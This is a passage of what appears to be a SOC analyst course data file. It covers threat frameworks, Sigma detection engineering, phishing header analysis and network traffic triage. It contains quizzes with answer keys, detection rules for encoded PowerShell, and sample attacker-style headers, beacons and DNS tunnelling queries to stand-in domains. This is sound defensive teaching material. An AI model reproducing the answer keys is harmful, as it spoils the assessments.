          { cat: "Rules", q: "What does a rule's level control?", opts: ["How fast it runs", "Whether the alert is noise, a notification, or something that pages someone", "How long data is kept", "Which agent it applies to"], a: 1, why: "Level is the escalation dial. Most tuning is adjusting level rather than deleting rules." },
          { cat: "Lists", q: "What is a CDB list for?", opts: ["Storing logs", "Checking a field against a list of known values such as blocklisted IPs", "Encrypting agent traffic", "Scoring host hardening"], a: 1, why: "CDB lists are lookup files that rules match against, which is how you add context like blocklists or approved accounts." },
          { cat: "FIM", q: "What makes a file integrity alert meaningful?", opts: ["Any change at all", "A baseline plus context: who changed it, when, and whether a package install explains it", "Only changes to binaries", "The file size"], a: 1, why: "Without a baseline and context, every change is noise. With them, a change to /etc/passwd at 2am is a finding." },
          { cat: "SCA", q: "What does a low SCA score tell you during triage?", opts: ["The host is compromised", "The host is poorly hardened, so the same finding carries more risk", "The agent is offline", "The ruleset is old"], a: 1, why: "SCA is context, not proof. A poorly hardened host raises the stakes of an otherwise minor finding." },
          { cat: "Response", q: "When should active response be enabled on a rule?", opts: ["Immediately, it is the point of the tool", "After watching the rule fire correctly for a week, with a timeout on the action", "Only for level 15 rules", "Never"], a: 1, why: "An automated block on a badly tuned rule is a self-inflicted outage. Watch first, then act, always with expiry." },
          { cat: "Tuning", q: "A rule fires 400 times a day on backup accounts. Best first move?", opts: ["Disable the rule", "Add an exception list for the backup accounts", "Raise the rule level", "Delete the alerts"], a: 1, why: "Narrow, do not disable. An exception keeps the detection for everyone else while removing the noise." }
        ]
      }
    },

    {
      num: 8, id: "m8", slug: "frameworks", phase: 2, hours: 8,
      title: "Frameworks, models and risk language",
      blurb: "Kill Chain, Diamond, Pyramid of Pain, ATT&CK, CVSS. The vocabulary that gets you taken seriously.",
      guide: "Framework names are not the point. Knowing which one to reach for in a ticket is.",
      lessons: [
        L("Kill Chain and Unified Kill Chain", "Reading", 10, [
          { p: "The Cyber Kill Chain splits an intrusion into seven stages: reconnaissance, weaponisation, delivery, exploitation, installation, command and control, actions on objective. It is a narrative skeleton, and its value is that it tells you where you are in the story." },
          { p: "Its weakness is that it was built for perimeter malware. Modern intrusions loop: an attacker establishes access, escalates, moves, and goes back to installation. The Unified Kill Chain fixes that by adding a second half, from discovery and privilege escalation through to actions on objective, and by allowing the phases to repeat." },
          { code: "# the question the kill chain answers in a ticket:\n# \"where in the intrusion is this alert?\"\n# delivery  -> a phish landed\n# installation -> a persistence mechanism appeared\n# C2 -> a beacon is checking in\n# actions on objective -> data is leaving" },
          { callout: { eyebrow: "In practice", p: "Use it to orient a reader fast: 'this is command and control, not delivery' tells the next analyst what to look for and what to ignore." } }
        ]),
        L("Diamond Model", "Reading", 9, [
          { p: "Four corners: adversary, infrastructure, capability, victim. Every event sits at the centre, and the value is that you can pivot around the diamond. From the infrastructure you may find other victims; from the capability you may find other infrastructure." },
          { p: "For an L1 the useful move is the pivot: an IP seen in one alert is infrastructure. Searching that IP across the estate is a diamond pivot, and it is how a single alert becomes a scope." },
          { callout: { eyebrow: "Triage habit", p: "When you have one indicator, ask which corner it belongs to, then pivot to the other three. That is the whole model in one sentence." } }
        ]),
        L("Pyramid of Pain", "Reading", 9, [
          { p: "Indicators are not equal. At the bottom are hashes and IP addresses: trivial for an attacker to change, so blocking them costs them almost nothing. At the top are tactics, techniques and procedures: how they work, which is expensive to change." },
          { ul: ["Hash, IP, domain: easy to change, low pain.", "Network and host artefacts: harder, medium pain.", "Tools: they have to replace their tooling.", "TTPs: they have to relearn their job."] },
          { p: "This is why a detection on 'encoded PowerShell from a document' outlives a blocklist of forty IPs. When you write a ticket, say which level your indicator sits at, because it tells the reader how long the fix will last." }
        ]),
        L("ATT&CK: tactics vs techniques", "Reading", 12, [
          { p: "ATT&CK is a matrix of what attackers do. The <strong>tactic</strong> is the goal, the why: persistence, privilege escalation, credential access. The <strong>technique</strong> is the how: T1053 scheduled task, T1003 OS credential dumping. Sub-techniques get more specific." },
          { p: "Read a technique page in two minutes: the description, the procedure examples (real groups that used it), and the detection section. That is enough to know whether your telemetry could see it." },
          { code: "# the mapping you will use most at L1\nT1110 brute force              -> failed logons, 4625\nT1053 scheduled task           -> 4698, Sysmon 1\nT1059.001 PowerShell           -> 4688 with -enc, Sysmon 1\nT1071 application layer C2     -> DNS and proxy logs\nT1003 credential dumping       -> Sysmon 10, LSASS access" },
          { callout: { eyebrow: "Why it matters", p: "ATT&CK is the shared language between a detection, a ticket and a job interview. 'T1110, and the rule caught it' is a sentence that lands." } }
        ]),
        L("CVSS metrics and scoring", "Reading", 11, [
          { p: "CVSS scores a vulnerability from 0 to 10 on its intrinsic properties. The base score has two halves: exploitability (attack vector, complexity, privileges required, user interaction) and impact (confidentiality, integrity, availability)." },
          { p: "The score is not risk. A 9.8 on a service you do not expose is not urgent; a 6.5 on your internet-facing VPN is. Risk is score times exposure times business value, and the base score only supplies the first term." },
          { code: "# reading a vector string\nCVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H  -> 9.8\n# AV:N network reachable, AC:L easy, PR:N no auth needed, UI:N no user action\n# that combination on an exposed host is the one to fix tonight" },
          { callout: { eyebrow: "Interview answer", p: "Say the score is the start of the conversation, not the end: exposure and asset value decide priority." } }
        ]),
        L("Vulnerability, exploit, risk", "Reading", 9, [
          { p: "Three words people use interchangeably and should not. A <strong>vulnerability</strong> is a weakness. An <strong>exploit</strong> is code or a method that uses it. <strong>Risk</strong> is the chance and the impact of that happening to you." },
          { p: "A vulnerability with no exploit and no exposure is a ticket. A vulnerability with a public exploit and an exposed host is an incident waiting to happen. The difference is context you have to gather, not a number you can look up." },
          { p: "This matters in triage because vulnerability alerts arrive with scores attached and no context. Your job is to add the context, not to repeat the score." }
        ]),
        L("Access control and data classification", "Reading", 10, [
          { p: "Two ideas that decide how bad a breach is. Access control models describe who can reach what: discretionary, mandatory, role-based, attribute-based. Most enterprise estates are role-based with a long tail of exceptions, and the exceptions are where incidents start." },
          { p: "Data classification tells you what the data is worth: public, internal, confidential, restricted. The categories that matter in security work are PII (personal), PHI (health), PSI (payment) and intellectual property, because each carries a legal obligation once it leaks." },
          { callout: { eyebrow: "Why an L1 should care", p: "The same alert is a different severity depending on what the host holds. A workstation with a finance share is not the same as a lab machine, and the ticket should say so." } }
        ]),
        L("Build a Navigator layer", "Practice", 18, [
          { p: "ATT&CK Navigator is a heat map of techniques. Build a layer with twelve techniques, then map each one to the log source in your own lab that would catch it." },
          { code: "# the layer is a JSON file\n{\"name\": \"My SOC Arena layer\",\n \"techniques\": [\n   {\"techniqueID\": \"T1053\", \"score\": 1, \"comment\": \"4698 + Sysmon 1\"},\n   {\"techniqueID\": \"T1003\", \"score\": 1, \"comment\": \"Sysmon 10 LSASS\"}\n ]}" },
          { p: "The value is the gap you find. A technique with no log source beside it is a detection you cannot build yet, and knowing that is the point of the exercise." }
        ])
      ],
      practical: { slug: "attack-navigator", title: "Twelve techniques, twelve log sources", min: 70, xp: 180, brief: "Build an ATT&CK Navigator layer for twelve techniques, map each to the log source in your own lab that would catch it, then score three CVEs and rank them.", steps: [{ t: "Pick twelve techniques", s: "From the M13 chain" }, { t: "Map each to a log source", s: "In your own lab" }, { t: "Score three CVEs", s: "CVSS metrics" }, { t: "Rank and justify", s: "One paragraph" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Kill Chain", q: "Which kill chain phase is a beacon checking in every 60 seconds?", opts: ["Delivery", "Exploitation", "Command and control", "Actions on objective"], a: 2, why: "A regular outbound check-in is C2. Delivery was the phish or the exploit that got them in." },
          { cat: "Kill Chain", q: "Why was the Unified Kill Chain introduced?", opts: ["To replace ATT&CK", "Because modern intrusions loop and include post-compromise phases", "To score vulnerabilities", "To classify data"], a: 1, why: "The original chain assumed a perimeter malware model. The unified version adds discovery, escalation and repeat phases." },
          { cat: "Diamond", q: "What are the four corners of the Diamond Model?", opts: ["Adversary, infrastructure, capability, victim", "Confidentiality, integrity, availability, risk", "Tactic, technique, procedure, tool", "Detect, contain, eradicate, recover"], a: 0, why: "The diamond lets you pivot between them; finding the infrastructure can reveal other victims." },
          { cat: "Pyramid", q: "Which indicator is cheapest for an attacker to change?", opts: ["A TTP", "A tool", "An IP address", "A registry key"], a: 2, why: "IPs sit at the bottom of the pyramid of pain. Blocking one costs the attacker almost nothing." },
          { cat: "Pyramid", q: "Why do TTP detections outlast indicator blocks?", opts: ["They are easier to write", "They describe how the attacker works, which is expensive to change", "They need no data", "They never false positive"], a: 1, why: "Changing a technique means relearning the job, which is why TTP-level detection lasts." },
          { cat: "ATT&CK", q: "In ATT&CK, what is the difference between a tactic and a technique?", opts: ["Tactic is the tool, technique is the goal", "Tactic is the goal, technique is how it is achieved", "They are synonyms", "Tactic is technical, technique is strategic"], a: 1, why: "Persistence is a tactic; a scheduled task is a technique." },
          { cat: "ATT&CK", q: "Which technique ID covers brute force?", opts: ["T1053", "T1110", "T1003", "T1071"], a: 1, why: "T1110 brute force. T1053 is scheduled task, T1003 credential dumping, T1071 application layer C2." },
          { cat: "CVSS", q: "A CVSS 9.8 on a service that is not exposed to the network means what?", opts: ["Fix it tonight regardless", "The score is intrinsic severity, not your risk; exposure decides priority", "Ignore it", "The score is wrong"], a: 1, why: "Risk needs exposure and asset value. The base score only describes the vulnerability." },
          { cat: "Risk", q: "What separates a vulnerability from risk?", opts: ["Nothing", "Risk includes the chance and impact of it being exploited in your environment", "A vulnerability is always worse", "Risk is only about money"], a: 1, why: "Vulnerability is the weakness; risk is what could happen to you because of it." },
          { cat: "Data", q: "Which classification matters legally the moment it leaks?", opts: ["Internal notes", "PII and PHI", "Public marketing", "Open source code"], a: 1, why: "Personal and health data carry legal obligations. That changes the severity of an otherwise routine alert." }
        ]
      }
    },

    {
      num: 9, id: "m9", slug: "detection-engineering", phase: 2, hours: 10,
      title: "Detection engineering and Sigma",
      blurb: "Write three rules, convert them to SPL and Wazuh, prove each fires, then tune one down.",
      guide: "A rule you have not seen fire is a rule you do not have.",
      lessons: [
        L("Anatomy of a detection", "Reading", 11, [
          { p: "Every useful detection has the same five parts: the behaviour, the data that shows it, the logic that isolates it, the threshold that makes it meaningful, and the response it deserves." },
          { ul: ["<strong>Behaviour</strong>: what the attacker does, in plain words. 'A document process launches an encoded shell.'", "<strong>Data</strong>: the log source and fields that would show it. Sysmon event 1, parent and command line.", "<strong>Logic</strong>: the condition that separates it from normal. parent ends with winword.exe AND command contains -enc.", "<strong>Threshold</strong>: how many, how often, over what window.", "<strong>Response</strong>: alert, ticket, or page."] },
          { p: "Write those five lines before you write any query. A rule without them is a query somebody saved." },
          { callout: { eyebrow: "The one thing to remember", p: "Start from the behaviour, not the query. A query that matches something interesting but describes no behaviour is not a detection." } }
        ]),
        L("False positive, false negative, benign", "Reading", 10, [
          { p: "Three different things, often confused. A <strong>false positive</strong> is an alert on activity that is not malicious. A <strong>false negative</strong> is malicious activity that produced no alert. <strong>Benign</strong> is a true positive that turned out to be legitimate: the behaviour really happened, it just was not an attack." },
          { p: "The distinction matters because the fixes are different. False positives mean the logic is too broad. False negatives mean a gap. Benign true positives mean the rule worked and the environment needs an exception." },
          { p: "A rule that fires on a legitimate admin tool every Tuesday is not broken. It is doing its job; the environment needs a documented exception, and the rule needs a comment saying why." }
        ]),
        L("The tuning loop", "Reading", 10, [
          { p: "Tuning is a loop, not a one-off: run it, read every alert, classify each one, change one thing, run it again. Changing several things at once means you learn nothing about which change mattered." },
          { code: "# the loop, written down\n1. run the rule over 7 days of data\n2. count: how many alerts, on how many hosts\n3. classify each: true / benign / false\n4. change exactly one of: scope, threshold, exclusion, level\n5. rerun, compare the count\n6. write the note: what changed and what would make you undo it" },
          { callout: { eyebrow: "Discipline", p: "One change at a time. The moment you change two things, you cannot tell which one fixed it, and next month nobody can reconstruct why the rule looks like that." } }
        ]),
        L("The Sigma rule format", "Reading", 12, [
          { p: "Sigma is a vendor-neutral way to write a detection. You describe the logic once, then convert it to whatever query language your SIEM uses. It is YAML, and the structure is small enough to learn in one sitting." },
          { code: "title: Encoded PowerShell from an Office process\nid: 4f1c2a3e-0000-4000-8000-000000000001\nstatus: experimental\ndescription: A document process launching PowerShell with an encoded command\nreferences:\n  - https://attack.mitre.org/techniques/T1059/001/\nlogsource:\n  product: windows\n  category: process_creation\ndetection:\n  selection:\n    ParentImage|endswith:\n      - '\\\\winword.exe'\n      - '\\\\excel.exe'\n    Image|endswith: '\\\\powershell.exe'\n    CommandLine|contains: '-enc'\n  condition: selection\nfalsepositives:\n  - Legitimate macro-driven automation\nlevel: high\ntags:\n  - attack.execution\n  - attack.t1059.001" },
          { p: "The fields that make a Sigma rule useful are the boring ones: <em>falsepositives</em>, <em>level</em>, and the ATT&CK tags. They are what the next analyst reads before deciding whether to trust it." }
        ]),
        L("Sigma to SPL and to Wazuh XML", "Reading", 12, [
          { p: "Conversion is mechanical until it is not. Most of a Sigma rule translates cleanly; the parts that do not are the ones worth knowing." },
          { code: "# the same rule as SPL\nindex=main sourcetype=XmlWinEventLog:Microsoft-Windows-Sysmon/Operational EventCode=1\n| eval parent=lower(ParentImage), img=lower(Image)\n| where (like(parent, \"%\\\\winword.exe\") OR like(parent, \"%\\\\excel.exe\"))\n  AND like(img, \"%\\\\powershell.exe\")\n  AND like(CommandLine, \"%-enc%\")\n| table _time, host, User, parent, img, CommandLine" },
          { ul: ["<strong>Field names differ</strong>: Sysmon in Splunk is XmlWinEventLog, in Wazuh it is different again.", "<strong>Wildcards differ</strong>: endswith becomes a like with a leading %, and case handling is explicit.", "<strong>Condition logic</strong>: a Sigma 'selection and not filter' becomes a where clause you have to write carefully.", "<strong>What never survives</strong>: assumptions about field extraction. If the field is not extracted, the rule silently matches nothing."] },
          { callout: { eyebrow: "Prove it", p: "After conversion, run the rule against a known-bad event and a known-good one. If it fires on neither, it is broken, not quiet." } }
        ]),
        L("Regex for triage", "Reading", 10, [
          { p: "You do not need to be a regex expert. You need six patterns that cover almost every triage question." },
          { code: "^                       start of string\n$                       end of string\n\\\\s                      any whitespace\n\\\\S                      anything but whitespace\n.*                      anything, greedy\n(?<name>...)            a named capture group\n[abc]                   one of these characters" },
          { p: "The practical use: pull a value out of a message you cannot otherwise parse, and match a known pattern such as an encoded PowerShell flag or a base64 blob. Keep it tight; a loose regex in a detection is a false positive generator." },
          { p: "Test every regex against real lines before it goes near a rule. Ten lines that should match and ten that should not, and check both." }
        ]),
        L("Detection as code", "Reading", 9, [
          { p: "Rules kept in a wiki rot. Rules kept in a repository get reviewed, versioned and tested, and you can answer 'why does this rule look like this' from the commit history." },
          { p: "The minimum version: Sigma files in a git repo, one directory per log source, a pull request for every change, and a note in the commit message saying what the rule detects and why it changed." },
          { p: "That is also how a detection engineer's portfolio looks, which is worth remembering when you build one in M22." }
        ]),
        L("Write and prove three rules", "Practice", 25, [
          { p: "Three rules, each written as Sigma, converted to SPL and to Wazuh XML, and each proven to fire against a supplied telemetry sample: the course ships recorded events for encoded PowerShell from a document process, a new service installed on a workstation, and a cron entry that downloads and executes." },
          { ul: ["Encoded PowerShell from a document process.", "A new service installed on a workstation.", "A cron entry that downloads and executes."] },
          { p: "For each one, record: the behaviour, the data source, the converted queries, the sample events you replayed, the alert it produced, and one false positive you then tuned away." },
          { callout: { eyebrow: "Why this is the module that gets you hired", p: "Anyone can write a query. Proving a rule fires, then tuning it, is the thing that separates a detection engineer from someone who reads about detections." } }
        ])
      ],
      practical: { slug: "sigma-rules", title: "Three rules, proven", min: 90, xp: 220, brief: "Write Sigma rules for encoded PowerShell, a new service and a suspicious cron, convert each to SPL and Wazuh, prove each fires against the supplied telemetry samples, then tune one to remove a false positive.", steps: [{ t: "Write three Sigma rules", s: "One per behaviour" }, { t: "Convert to SPL and XML", s: "sigmac or pySigma" }, { t: "Prove each fires", s: "Supplied samples" }, { t: "Tune one down", s: "Remove a false positive" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Anatomy", q: "What are the five parts of a detection?", opts: ["Query, index, time, user, host", "Behaviour, data, logic, threshold, response", "Rule, alert, ticket, SLA, closure", "Tactic, technique, procedure, tool, group"], a: 1, why: "Behaviour first. A query without a described behaviour is just a saved search." },
          { cat: "Anatomy", q: "A rule fires on a legitimate admin tool every Tuesday. What is it?", opts: ["A false positive", "A false negative", "A benign true positive", "A broken rule"], a: 2, why: "The behaviour genuinely happened; it just was not an attack. The fix is a documented exception, not deleting the rule." },
          { cat: "Anatomy", q: "Malicious activity happens and nothing alerts. What is that?", opts: ["False positive", "False negative", "Benign true positive", "True negative"], a: 1, why: "A false negative is a gap: the behaviour occurred and the detection missed it." },
          { cat: "Tuning", q: "Why change one thing at a time when tuning?", opts: ["It is faster", "Otherwise you cannot tell which change mattered", "The SIEM requires it", "It avoids false positives"], a: 1, why: "Multiple simultaneous changes destroy the evidence of what worked." },
          { cat: "Sigma", q: "What problem does Sigma solve?", opts: ["Storing logs", "Writing a detection once and converting it to different SIEM query languages", "Encrypting rules", "Scoring risk"], a: 1, why: "Sigma is vendor-neutral detection logic, converted to SPL, Wazuh XML, or whatever the platform needs." },
          { cat: "Sigma", q: "Which Sigma fields matter most to the next analyst?", opts: ["Title and id", "falsepositives, level and ATT&CK tags", "Status and author", "Description only"], a: 1, why: "They tell the reader how noisy it is, how serious, and what behaviour it maps to." },
          { cat: "Sigma", q: "A converted rule fires on neither a known-bad nor a known-good event. What is wrong?", opts: ["The rule is quiet", "It is broken: a field is not extracted or the logic never matches", "The data is missing", "The level is too low"], a: 1, why: "Prove both directions after conversion. Firing on nothing at all is a broken rule, not a tuned one." },
          { cat: "Regex", q: "Which regex captures a value for later use?", opts: ["[abc]", ".*", "(?<name>...)", "^"], a: 2, why: "A named capture group lets the pipeline refer to the value as a field." },
          { cat: "Regex", q: "Why test a regex on lines that should NOT match?", opts: ["To check performance", "Because a loose pattern matching too much is a false positive generator", "It is optional", "To validate the syntax"], a: 1, why: "Over-matching is the usual failure. Both directions need testing." },
          { cat: "Process", q: "Why keep detection rules in a git repository?", opts: ["To back up files", "Versioning and review give you the history of why a rule looks like it does", "It makes them faster", "It is required by Sigma"], a: 1, why: "Detection as code means the rule's history is answerable, which is what stops ruleset archaeology." }
        ]
      }
    },

    {
      num: 10, id: "m10", slug: "phishing", phase: 3, hours: 10,
      title: "Phishing analysis",
      blurb: "Headers, SPF, DKIM, DMARC alignment, redirect chains, and the two tickets you write at the end.",
      guide: "The most common alert in every SOC. Get this one fast and you will look competent in week one.",
      lessons: [
        L("Email flow and the Received chain", "Reading", 12, [
          { p: "An email is a sequence of handoffs, and every server that touches it adds a Received header at the top. Read them bottom-up: the bottom entry is the first server, the top is the one that delivered it to you." },
          { code: "Received: from mx1.victim.com (mx1.victim.com [203.0.113.10])\n  by inbox.victim.com with ESMTPS id x9f2\n  for <analyst@victim.com>; Thu, 1 Jan 2027 09:14:02 +0000\nReceived: from mail.attacker.example (unknown [45.9.148.3])\n  by mx1.victim.com with ESMTP id a71c\n  for <analyst@victim.com>; Thu, 1 Jan 2027 09:13:58 +0000" },
          { p: "The bottom line is the claim: a host calling itself mail.attacker.example at 45.9.148.3 handed this to your mail server. Everything above it is your own infrastructure being honest. If the bottom hop's IP does not match the domain's real sending infrastructure, you have your finding." },
          { callout: { eyebrow: "The one thing to remember", p: "Read Received bottom-up, and trust the entries your own servers wrote. The top entry is often the only one that has not been forged." } }
        ]),
        L("Return-Path, Message-ID, Reply-To", "Reading", 10, [
          { p: "Three headers that disagree with each other in almost every phish. The <strong>From</strong> is what the user sees. The <strong>Return-Path</strong> is where bounces go. The <strong>Reply-To</strong> is where a reply actually goes. The <strong>Message-ID</strong> should match the domain that sent it." },
          { p: "The classic pattern: From is your bank, Return-Path is a compromised marketing domain, Reply-To is a free webmail address. The user sees the bank; the reply goes to the attacker." },
          { p: "Check the Message-ID's domain against the From domain. A mismatch is not proof on its own, but combined with a failed alignment it is enough for a verdict." }
        ]),
        L("SPF, DKIM and DMARC alignment", "Reading", 13, [
          { p: "Three controls, and the one that matters is alignment, not the pass. <strong>SPF</strong> says which IPs may send for a domain. <strong>DKIM</strong> signs the message so it cannot be altered. <strong>DMARC</strong> asks for both to be <em>aligned</em> with the From domain, and tells receivers what to do when they are not." },
          { p: "The confusing part, and the interview question: SPF can pass while the message is still a phish, because SPF checks the envelope sender, not the From header. If the attacker sends from their own domain with a valid SPF record but puts your bank in the From, SPF passes and DMARC alignment fails." },
          { code: "Authentication-Results: mx1.victim.com;\n  spf=pass smtp.mailfrom=mailer.attacker.example;\n  dkim=pass header.d=attacker.example;\n  dmarc=fail header.from=yourbank.example\n# both pass, and the mail is still a phish: the domains do not align" },
          { callout: { eyebrow: "Verdict language", p: "Say 'DMARC failed on alignment' rather than 'SPF failed'. It is accurate and it shows you know which control actually did the work." } }
        ]),
        L("URL redirect chains", "Reading", 10, [
          { p: "Phishing URLs rarely point at the payload directly. They bounce: a shortener, then a tracking domain, then a legitimate service abused as a redirector, then the harvest page. Each hop exists to defeat blocklists and to make the URL look harmless." },
          { p: "Submit the URL to urlscan.io and follow the chain rather than opening it. The final landing page, the IP it sits on, and the certificate are what you report." },
          { p: "The other trick is a link whose text and href differ. Check the href, not the text, and in a ticket quote both if they differ." }
        ]),
        L("Attachment types and what they carry", "Reading", 10, [
          { p: "The extension tells you less than the file's real type. A .docm carries macros, a .html attachment is a local credential page, an .iso or .img bypasses mark-of-the-web, and a .lnk runs a command when double-clicked." },
          { ul: ["<strong>Office with macros</strong>: enables content, runs the payload.", "<strong>Archives</strong>: hide the real extension, and often carry the password in the body.", "<strong>HTML attachments</strong>: a credential page that never needs a URL.", "<strong>ISO/IMG</strong>: a container Windows will mount, which sidesteps download warnings.", "<strong>PDF</strong>: usually a link, sometimes a script action."] },
          { p: "Hash the attachment and check it before you open anything. In this course you never open a live attachment outside the lab." }
        ]),
        L("Credential harvest pages", "Reading", 10, [
          { p: "The page that collects the password is the point of the campaign. It is usually a cloned login page on a domain that looks close to the real one: a hyphen, a different TLD, a homoglyph." },
          { p: "What to capture for the ticket: the final URL, the domain's registration age, the certificate issuer, and whether the page posts credentials anywhere (a form action to a different host is the giveaway)." },
          { p: "If the user already typed their password, the containment is a password reset plus a session revocation, not just a block. Say that in the ticket; it is the part people forget." }
        ]),
        L("The user-reported phish workflow", "Reading", 9, [
          { p: "Most real phish arrive through the report button, not a detection. The workflow is: take the report, analyse the headers and URL, classify, then respond across the whole estate, because whoever reported it is rarely the only recipient." },
          { code: "# the search that finds every other recipient\nindex=mail subject=\"<exact subject>\"\n| stats count by recipient, action\n| sort -count" },
          { p: "Then the response: purge from mailboxes, block the domain or URL, and tell the users what to do if they clicked. A single-user fix for a campaign is a missed scope." }
        ]),
        L("Analyse five emails", "Practice", 25, [
          { p: "Five emails: two of your own, three samples. For each one, pull the headers, check the Received chain, check alignment, follow the URLs, hash the attachments, and classify it." },
          { p: "Write two triage tickets in the format from M1: what triggered it, what the evidence says, what you checked, what you could not check, and the verdict. Those two tickets are portfolio artefacts." }
        ])
      ],
      practical: { slug: "phish-triage", title: "Five emails, two tickets", min: 80, xp: 200, brief: "Analyse five emails, pull indicators with a header analyser, run the URLs through urlscan and VirusTotal, classify each one, and write two triage tickets.", steps: [{ t: "Read the headers", s: "Sender, SPF, reply-to" }, { t: "Search the mail index", s: "Find every recipient" }, { t: "Write your verdict", s: "Malicious or benign" }, { t: "Submit", s: "Graded in a minute" }] },
      test: {
        count: 10, pass: 80,
        questions: [
          { cat: "Headers", q: "In what order do you read the Received chain?", opts: ["Top to bottom", "Bottom to top, because the bottom is the first hop", "Alphabetically", "Only the top entry matters"], a: 1, why: "Each server prepends, so the bottom entry is the original sender and the top is your own delivery." },
          { cat: "Headers", q: "The From says yourbank.example and the Reply-To is a free webmail address. What does that suggest?", opts: ["Nothing unusual", "Replies are designed to go to the attacker", "The bank uses webmail", "A misconfigured mail server"], a: 1, why: "A Reply-To that leaves the From domain is a standard phish pattern." },
          { cat: "Authentication", q: "SPF passes and DMARC fails. How is that possible?", opts: ["It is not", "SPF checks the envelope sender, DMARC requires alignment with the From domain", "SPF is broken", "DKIM overrides SPF"], a: 1, why: "SPF can pass for the attacker's own domain while the From header claims a different one, so alignment fails." },
          { cat: "Authentication", q: "What does DKIM prove?", opts: ["The sender is trustworthy", "The message was signed by a domain and has not been altered in transit", "The IP is allowed to send", "The user opened it"], a: 1, why: "DKIM is integrity plus domain signing. Trust is a separate judgement." },
          { cat: "Authentication", q: "Which is the accurate verdict sentence?", opts: ["SPF failed so it is a phish", "DMARC failed on alignment, so the From domain did not authorise this message", "The email looks fake", "It came from a bad IP"], a: 1, why: "Naming alignment shows you know which control did the work." },
          { cat: "URLs", q: "Why follow a URL in urlscan rather than opening it?", opts: ["It is faster", "It reveals the redirect chain and landing page without exposing your machine", "It blocks the site", "It shows the email body"], a: 1, why: "You get the chain, the landing host and the certificate without touching the payload." },
          { cat: "Attachments", q: "Which attachment type bypasses mark-of-the-web by mounting a container?", opts: [".docx", ".pdf", ".iso or .img", ".txt"], a: 2, why: "ISO and IMG mount as drives in Windows, sidestepping the download warning on the contents." },
          { cat: "Attachments", q: "An .html attachment in a phish is usually what?", opts: ["A newsletter", "A local credential harvest page that needs no URL", "A signature file", "An error"], a: 1, why: "The attachment is the phishing page itself, rendered from disk." },
          { cat: "Response", q: "A user reports a phish and says they typed their password. What does containment include?", opts: ["Delete the email only", "Password reset and session revocation, plus purge and block", "Block the sender only", "Nothing more"], a: 1, why: "The credential is already exposed. Reset and revoke sessions, then handle the rest of the campaign." },
          { cat: "Response", q: "Why search the mail index by subject after one report?", opts: ["To find the sender", "Because the campaign went to more people than the reporter", "To check the headers", "To count the attachments"], a: 1, why: "A single-user fix leaves the rest of the recipients exposed. Scope it estate-wide." }
        ]
      }
    },

    {
      num: 11, id: "m11", slug: "network-traffic", phase: 3, hours: 12,
      title: "Network traffic and IDS analysis",
      blurb: "Four PCAPs from real malware traffic, one C2 channel to find, one Snort rule to write.",
      guide: "Beacon maths is the part everyone gets wrong the first time. Interval, jitter, size.",
      lessons: [
        L("The PCAP triage workflow", "Reading", 12, [
          { p: "A PCAP is thousands of packets and one story. The workflow is always the same: start with the summary, narrow to a host, narrow to a session, then read the content only of the session that matters." },
          { ul: ["<strong>1. Protocol hierarchy</strong>: what kind of traffic is in here, and what is unusual for this network.", "<strong>2. Conversations</strong>: who talked to whom, how much, for how long.", "<strong>3. Endpoints</strong>: which hosts are loud, which are quiet.", "<strong>4. Isolate</strong>: one host, one session, by 5-tuple.", "<strong>5. Read</strong>: follow the stream, export the object."] },
          { code: "$ tshark -r case.pcapng -q -z io,phs | head -30\n$ tshark -r case.pcapng -q -z conv,tcp | sort -k5 -nr | head\n# then, once you have a suspect host:\n$ tshark -r case.pcapng -Y \"ip.addr==10.1.4.19\" -T fields -e ip.dst -e tcp.dstport | sort | uniq -c | sort -rn" },
          { callout: { eyebrow: "The one thing to remember", p: "Never scroll a PCAP. Every step narrows the question until one session is left, and only then do you look at bytes." } }
        ]),
        L("Wireshark filters that do the work", "Reading", 11, [
          { p: "Ten filters cover almost every triage. Learn these and you can ignore the rest until you need them." },
          { code: "ip.addr == 10.1.4.19                     # any traffic to or from a host\nip.src == 10.1.4.19 && tcp.flags.syn == 1 # who it tried to reach\ndns                                        # all DNS queries\nhttp.request.method == \"POST\"              # uploads and logins\ntls.handshake.extensions_server_name       # the SNI hostnames\nhttp.response.code >= 400                  # failures worth reading\ntcp.analysis.retransmission                # a flaky link, or evasion\nframe contains \"cmd.exe\"                   # a string anywhere in the packet\nftp-data or smtp-data                      # cleartext payloads" },
          { p: "Filters are cheap and display filters are not the same as capture filters: a capture filter decides what is recorded, a display filter decides what you see. If the packet is not in the file, no display filter will find it." }
        ]),
        L("Protocol hierarchy and expert information", "Reading", 10, [
          { p: "Two built-in summaries that answer the first question in about ten seconds. The <strong>protocol hierarchy</strong> shows the mix: mostly TLS with a slice of SMB is a normal workstation; 80% SMB on a workstation is not." },
          { p: "The <strong>expert information</strong> panel lists what Wireshark thinks is wrong: retransmissions, zero-window, malformed packets, resets. Not all of it is malicious, but a sudden run of resets or malformed packets in one conversation is worth a look." },
          { p: "Neither tells you what happened. They tell you where to look next, which is exactly what you need at the start." }
        ]),
        L("C2 beacon patterns", "Reading", 13, [
          { p: "Malware that calls home usually calls home on a schedule. The schedule is the detection: interval, jitter and size. A browser refresh is irregular and large; a beacon is regular, small, and repeats." },
          { code: "# the shape of a beacon, from flow data\n10.1.4.19 -> 45.9.148.3:443   412 bytes   09:00:03\n10.1.4.19 -> 45.9.148.3:443   418 bytes   09:01:04\n10.1.4.19 -> 45.9.148.3:443   409 bytes   09:02:02\n10.1.4.19 -> 45.9.148.3:443   415 bytes   09:03:05\n# interval ~61s, jitter a few seconds, size constant, direction one-way" },
          { p: "Jitter exists to defeat simple interval detection, so look at the distribution rather than a single gap: if the mean is 60 seconds and the spread is two seconds, that is machine timing, not a human." },
          { callout: { eyebrow: "The maths", p: "Interval regularity plus small consistent size plus one direction is the whole case. Volume alone proves nothing; a backup is large and legitimate." } }
        ]),
        L("DNS tunnelling", "Reading", 10, [
          { p: "DNS is the most reliable way out of a network, because almost every network allows it. Tunnelling encodes data into the query: a long random label, a subdomain per chunk, answers that carry data back." },
          { ul: ["Long labels, high entropy: base32 or base64 in the subdomain.", "Many queries to one domain, all TXT or all A.", "Consistent query size, because the encoder pads to a fixed chunk.", "One client, one domain, no other traffic to it."] },
          { code: "# what it looks like\nq: 8f3a9c2b1d.exfil.example.com   TXT\nq: 7c1e4d9a2f.exfil.example.com   TXT\n# hundreds of these, one host, a few minutes" },
          { p: "The response side matters too: an unusually large TXT answer is how commands come back in. If you only log queries, you see half the conversation." }
        ]),
